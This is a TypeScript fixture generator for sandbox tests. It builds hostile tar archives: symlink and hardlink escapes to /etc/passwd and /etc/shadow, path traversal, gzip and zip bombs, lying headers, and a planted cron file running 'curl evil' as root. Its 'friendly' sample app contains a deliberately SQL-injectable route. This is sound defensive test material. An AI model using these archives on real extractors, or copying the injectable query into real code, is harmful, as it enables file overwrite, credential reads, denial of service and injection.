/**
 * Builds the hostile archives the sandbox tests use (Phase 1, T-P1-SBX).
 *
 * They are generated, never committed: an archive that claims to unpack to two gigabytes is a few
 * kilobytes of headers, and a repository full of bombs is not something to keep in a working copy.
 */
import fs from 'node:fs';
import path from 'node:path';
import zlib from 'node:zlib';

const BLOCK = 512;

export interface TarMember {
  name: string;
  /** File contents. Omitted for directories and links. */
  body?: Buffer | string;
  type?: 'file' | 'directory' | 'symlink' | 'hardlink' | 'fifo';
  linkName?: string;
  /** Claim a size the body does not have: this is how an archive bomb is written. */
  declaredSize?: number;
  mode?: number;
}

function octal(value: number, length: number): string {
  return value.toString(8).padStart(length - 1, '0') + '\0';
}

function typeFlag(member: TarMember): string {
  switch (member.type) {
    case 'directory':
      return '5';
    case 'symlink':
      return '2';
    case 'hardlink':
      return '1';
    case 'fifo':
      return '6';
    default:
      return '0';
  }
}

function header(member: TarMember, size: number): Buffer {
  const buf = Buffer.alloc(BLOCK, 0);
  const name = Buffer.from(member.name, 'binary');
  name.copy(buf, 0, 0, Math.min(100, name.length));
  buf.write(octal(member.mode ?? 0o644, 8), 100, 'latin1');
  buf.write(octal(0, 8), 108, 'latin1');
  buf.write(octal(0, 8), 116, 'latin1');
  buf.write(octal(size, 12), 124, 'latin1');
  buf.write(octal(Math.floor(Date.now() / 1000), 12), 136, 'latin1');
  buf.write('        ', 148, 'latin1'); // checksum placeholder
  buf.write(typeFlag(member), 156, 'latin1');
  if (member.linkName) buf.write(member.linkName, 157, 'latin1');
  buf.write('ustar\0', 257, 'latin1');
  buf.write('00', 263, 'latin1');

  let sum = 0;
  for (let i = 0; i < BLOCK; i++) sum += buf[i];
  buf.write(`${sum.toString(8).padStart(6, '0')}\0 `, 148, 'latin1');
  return buf;
}

/** Write a tar (optionally gzipped) from a list of members. */
export function writeTar(target: string, members: TarMember[], opts: { gzip?: boolean } = {}): string {
  const chunks: Buffer[] = [];
  for (const member of members) {
    const body = member.body === undefined ? Buffer.alloc(0) : Buffer.isBuffer(member.body) ? member.body : Buffer.from(member.body, 'utf8');
    const size = member.declaredSize ?? (member.type && member.type !== 'file' ? 0 : body.length);
    chunks.push(header(member, size));
    if (body.length) {
      chunks.push(body);
      const pad = body.length % BLOCK === 0 ? 0 : BLOCK - (body.length % BLOCK);
      if (pad) chunks.push(Buffer.alloc(pad, 0));
    }
  }
  chunks.push(Buffer.alloc(BLOCK * 2, 0));

  const tar = Buffer.concat(chunks);
  fs.mkdirSync(path.dirname(target), { recursive: true });
  fs.writeFileSync(target, opts.gzip ? zlib.gzipSync(tar) : tar);
  return target;
}

/** A small, ordinary repository: the control every hostile case is compared against. */
export function friendlyRepo(target: string): string {
  return writeTar(
    target,
    [
      { name: 'repo-abc123/', type: 'directory' },
      { name: 'repo-abc123/README.md', body: '# demo\n' },
      { name: 'repo-abc123/src/', type: 'directory' },
      {
        name: 'repo-abc123/src/app.js',
        body: "const express = require('express');\nconst app = express();\napp.get('/u', (req, res) => db.query('SELECT * FROM u WHERE id = ' + req.query.id));\n",
      },
      { name: 'repo-abc123/package.json', body: '{"name":"demo","version":"1.0.0"}\n' },
    ],
    { gzip: true }
  );
}

export const HOSTILE = {
  /** T-P1-SBX-01: a link pointing at a file on the host. */
  symlinkEscape: (target: string) =>
    writeTar(target, [
      { name: 'repo/', type: 'directory' },
      { name: 'repo/passwd', type: 'symlink', linkName: '/etc/passwd' },
      { name: 'repo/hardlink', type: 'hardlink', linkName: '/etc/shadow' },
      { name: 'repo/ok.js', body: 'const a = 1;\n' },
    ]),

  /** T-P1-SBX-02a: a member with an absolute path. */
  absolutePath: (target: string) =>
    writeTar(target, [
      { name: 'repo/ok.js', body: 'const a = 1;\n' },
      { name: '/etc/cron.d/planted', body: '* * * * * root curl evil\n' },
    ]),

  /** T-P1-SBX-02b: a member that climbs out with `..`. */
  dotDotPath: (target: string) =>
    writeTar(target, [
      { name: 'repo/ok.js', body: 'const a = 1;\n' },
      { name: 'repo/../../planted.sh', body: 'echo planted\n' },
    ]),

  /**
   * T-P1-SBX-03a: a gzip bomb. A few hundred kilobytes on disk that open into a hundred megabytes,
   * which is the cheap way to make a reader allocate for ever.
   */
  gzipBomb: (target: string, expandedBytes = 100 * 1024 ** 2) =>
    writeTar(target, [{ name: 'repo/zeros.bin', body: Buffer.alloc(expandedBytes, 0) }], { gzip: true }),

  /**
   * T-P1-SBX-03b: members that each stay under the per-file limit but together pass the total.
   * Only adding the sizes up as the headers go by catches this one.
   */
  archiveBomb: (target: string, members = 10, eachBytes = 200 * 1024) =>
    writeTar(target, [
      { name: 'repo/', type: 'directory' },
      ...Array.from({ length: members }, (_, i) => ({
        name: `repo/chunk${i}.bin`,
        body: Buffer.alloc(eachBytes, 0x41),
      })),
    ]),

  /** A header that claims a size the archive does not contain. */
  lyingHeader: (target: string) =>
    writeTar(target, [
      { name: 'repo/', type: 'directory' },
      { name: 'repo/short.bin', body: Buffer.alloc(BLOCK, 0x41), declaredSize: 8 * 1024 ** 3 },
    ]),

  /** T-P1-SBX-04: more members than the limit allows. */
  tooManyFiles: (target: string, count: number) =>
    writeTar(
      target,
      Array.from({ length: count }, (_, i) => ({ name: `repo/f${i}.txt`, body: 'x' }))
    ),

  /** T-P1-SBX-05: nesting far deeper than any real repository. */
  deepNesting: (target: string, depth: number) =>
    writeTar(target, [{ name: `repo/${Array.from({ length: depth }, (_, i) => `d${i}`).join('/')}/deep.js`, body: 'const a = 1;\n' }]),

  /** T-P1-SBX-06: one enormous minified line. */
  minifiedLine: (target: string, bytes: number) =>
    writeTar(target, [
      { name: 'repo/', type: 'directory' },
      { name: 'repo/bundle.min.js', body: `${'a'.repeat(bytes)}\n` },
      { name: 'repo/small.js', body: 'const a = 1;\n' },
    ]),

  /** T-P1-SBX-07: names with invalid UTF-8, newlines and control characters. */
  awkwardNames: (target: string) =>
    writeTar(target, [
      { name: 'repo/', type: 'directory' },
      { name: 'repo/norm.js', body: 'const a = 1;\n' },
      { name: 'repo/line\nbreak.js', body: 'const b = 2;\n' },
      { name: `repo/${Buffer.from([0xff, 0xfe, 0x41]).toString('binary')}.js`, body: 'const c = 3;\n' },
      { name: 'repo/tab\there.js', body: 'const d = 4;\n' },
    ]),

  /** T-P1-SBX-08: a zip bomb sitting inside an otherwise ordinary repository. */
  nestedZipBomb: (target: string) => {
    const deflated = zlib.deflateRawSync(Buffer.alloc(50 * 1024 ** 2, 0));
    return writeTar(target, [
      { name: 'repo/', type: 'directory' },
      { name: 'repo/app.js', body: 'const a = 1;\n' },
      { name: 'repo/fixtures/bomb.zip', body: deflated },
    ]);
  },

  /** A file that is one byte over the per-file limit, next to a file that is not. */
  oversizedFile: (target: string, bytes: number) =>
    writeTar(target, [
      { name: 'repo/', type: 'directory' },
      { name: 'repo/big.bin', body: Buffer.alloc(bytes, 0x42) },
      { name: 'repo/small.js', body: 'const a = 1;\n' },
    ]),

  /** A device node, which must never be created. */
  deviceNode: (target: string) =>
    writeTar(target, [
      { name: 'repo/', type: 'directory' },
      { name: 'repo/pipe', type: 'fifo' },
      { name: 'repo/ok.js', body: 'const a = 1;\n' },
    ]),
};
